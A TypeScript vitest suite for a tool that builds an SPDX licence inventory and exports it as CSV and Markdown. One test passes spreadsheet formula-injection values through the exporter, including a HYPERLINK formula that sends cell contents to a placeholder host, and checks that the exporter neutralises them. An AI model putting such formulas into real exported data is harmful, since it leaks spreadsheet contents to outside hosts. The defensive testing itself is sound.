import { describe, expect, it } from 'vitest';
import { loadFixture, loadedFromText } from '../test-fixtures';
import { addDocument, addDocuments, emptyWorkspace } from '../workspace/workspace';
import { kindOf, licenseInventory, licenseInventoryToCsv, licenseInventoryToMarkdown } from './licenses';

/**
 * The licence inventory counts identifiers, never judges them. Pinned:
 * expressions are split into identifiers (exceptions excluded), a package
 * counts once per identifier however many fields name it, absent values
 * and unparseable values are counted apart, and the four identifier kinds
 * come out right.
 */

const spdx = (packages: string[][]) =>
  loadedFromText(
    'l.spdx',
    [
      'SPDXVersion: SPDX-2.3',
      'DataLicense: CC0-1.0',
      'SPDXID: SPDXRef-DOCUMENT',
      'DocumentName: l',
      'DocumentNamespace: https://example.org/spdxdocs/l',
      'Creator: Organization: ACME',
      'Created: 2026-06-01T10:00:00Z',
      '',
      ...packages.flatMap((lines, i) => [
        `PackageName: p${i}`,
        `SPDXID: SPDXRef-P${i}`,
        'PackageDownloadLocation: NOASSERTION',
        ...lines,
        '',
      ]),
    ].join('\n'),
  );

describe('licenseInventory', () => {
  it('aggregates identifiers across fields, packages and expressions', () => {
    const ws = addDocument(
      emptyWorkspace,
      spdx([
        ['PackageLicenseDeclared: MIT', 'PackageLicenseConcluded: MIT'],
        ['PackageLicenseDeclared: Apache-2.0 OR MIT'],
        ['PackageLicenseDeclared: GPL-2.0-only WITH Classpath-exception-2.0', 'PackageLicenseConcluded: GPL-2.0'],
        ['PackageLicenseDeclared: LicenseRef-scancode-proprietary-license'],
        ['PackageLicenseDeclared: NOASSERTION'],
        ['PackageLicenseDeclared: MIT License'], // a name, not an expression
      ]),
    ).workspace;
    const inv = licenseInventory(ws);

    expect(inv.packagesTotal).toBe(6);
    expect(inv.withoutDeclared).toBe(1); // NOASSERTION
    expect(inv.withoutConcluded).toBe(4); // only two packages state one
    expect(inv.unparseable).toBe(1); // "MIT License"

    const byId = Object.fromEntries(inv.rows.map((r) => [r.id, r]));
    expect(byId.MIT).toMatchObject({ kind: 'listed', declared: 2, concluded: 1, packages: 2, documents: 1 });
    expect(byId['Apache-2.0']).toMatchObject({ kind: 'listed', packages: 1 });
    expect(byId['GPL-2.0-only']).toMatchObject({ kind: 'listed', declared: 1, concluded: 0 });
    expect(byId['GPL-2.0']).toMatchObject({ kind: 'deprecated', declared: 0, concluded: 1 });
    expect(byId['LicenseRef-scancode-proprietary-license']).toMatchObject({ kind: 'ref' });
    // The exception after WITH is not a licence and never becomes a row.
    expect(byId['Classpath-exception-2.0']).toBeUndefined();
    // Most-used first, then by id.
    expect(inv.rows[0]!.id).toBe('MIT');
  });

  it('counts documents separately from packages across a cascade', () => {
    const a = loadedFromText('a.spdx.json', loadFixture('cascade/leaf.spdx.json'));
    const b = spdx([['PackageLicenseDeclared: MIT']]);
    const ws = addDocuments(emptyWorkspace, [a, b]).workspace;
    const inv = licenseInventory(ws);
    const mit = inv.rows.find((r) => r.id === 'MIT');
    expect(mit).toBeDefined();
    expect(mit!.documents).toBeGreaterThanOrEqual(1);
    expect(inv.packagesTotal).toBe(
      [...ws.documents.values()].reduce((n, d) => n + d.document.elements.filter((e) => e.kind === 'package').length, 0),
    );
  });

  it('classifies identifiers without rating them', () => {
    expect(kindOf('MIT')).toBe('listed');
    expect(kindOf('GPL-2.0')).toBe('deprecated');
    expect(kindOf('LicenseRef-acme')).toBe('ref');
    expect(kindOf('DocumentRef-x:LicenseRef-acme')).toBe('ref');
    expect(kindOf('Acme-Proprietary-1.0')).toBe('unknown');
  });

  it('exports CSV and Markdown with the counts and the disclaimer', () => {
    const ws = addDocument(emptyWorkspace, spdx([['PackageLicenseDeclared: MIT, with a comma']])).workspace;
    const inv = licenseInventory(ws);
    const csv = licenseInventoryToCsv(inv);
    expect(csv.split('\n')[0]).toBe('identifier,status,declared,concluded,packages,documents');
    const md = licenseInventoryToMarkdown(inv, { generatedAt: '2026-09-25' });
    expect(md).toContain('# License inventory');
    expect(md).toContain('states nothing about what a licence obliges');
    expect(md).toContain('With a value that is not an SPDX expression: 1');
  });

  it('exports an identifier a spreadsheet would compute as text', () => {
    // `-2+3` is a valid idstring (letters, digits, `.`, `-`, `+`); Excel would show 1.
    const ws = addDocument(
      emptyWorkspace,
      spdx([['PackageLicenseDeclared: -2+3'], ['PackageLicenseDeclared: MIT']]),
    ).workspace;
    const lines = licenseInventoryToCsv(licenseInventory(ws)).split('\n');
    expect(lines).toContain("'-2+3,unknown,1,0,1,1");
    expect(lines).toContain('MIT,listed,1,0,1,1');

    const row = { kind: 'unknown', declared: 1, concluded: 0, packages: 1, documents: 1 } as const;
    const csv = licenseInventoryToCsv({
      rows: [{ id: '=HYPERLINK("http://example.org/?"&A1,"click")', ...row }],
      packagesTotal: 1,
      withoutDeclared: 0,
      withoutConcluded: 1,
      unparseable: 0,
    });
    expect(csv.split('\n')[1]).toBe(`"'=HYPERLINK(""http://example.org/?""&A1,""click"")",unknown,1,0,1,1`);

    const cells = licenseInventoryToCsv({ rows: [{ id: '@a1/b1', ...row }], packagesTotal: 1, withoutDeclared: 0, withoutConcluded: 1, unparseable: 0 });
    expect(cells.split('\n')[1]).toBe("'@a1/b1,unknown,1,0,1,1");
  });
});

describe('licenseInventory on SPDX 3', () => {
  it('reads the 3.0.1 expression dialect instead of counting it as unparseable', () => {
    const ci = '_:ci';
    const graph = JSON.stringify({
      '@context': 'https://spdx.org/rdf/3.0.1/spdx-context.jsonld',
      '@graph': [
        { type: 'CreationInfo', '@id': ci, specVersion: '3.0.1', created: '2026-06-01T10:00:00Z' },
        { type: 'SpdxDocument', spdxId: 'https://acme.example/doc/inv', creationInfo: ci, name: 'inv' },
        { type: 'software_Package', spdxId: 'https://acme.example/pkg/a', creationInfo: ci, name: 'a' },
        { type: 'simplelicensing_LicenseExpression', spdxId: 'https://acme.example/lic/1', creationInfo: ci, simplelicensing_licenseExpression: 'GPL-2.0-only with DocumentRef-d:AdditionRef-x' },
        { type: 'Relationship', spdxId: 'https://acme.example/rel/1', creationInfo: ci, from: 'https://acme.example/pkg/a', relationshipType: 'hasDeclaredLicense', to: ['https://acme.example/lic/1'] },
      ],
    });
    const ws = addDocument(emptyWorkspace, loadedFromText('inv.spdx3.json', graph)).workspace;
    const inv = licenseInventory(ws);
    expect(inv.unparseable).toBe(0);
    expect(inv.rows.map((r) => r.id)).toEqual(['GPL-2.0-only']);
  });
});
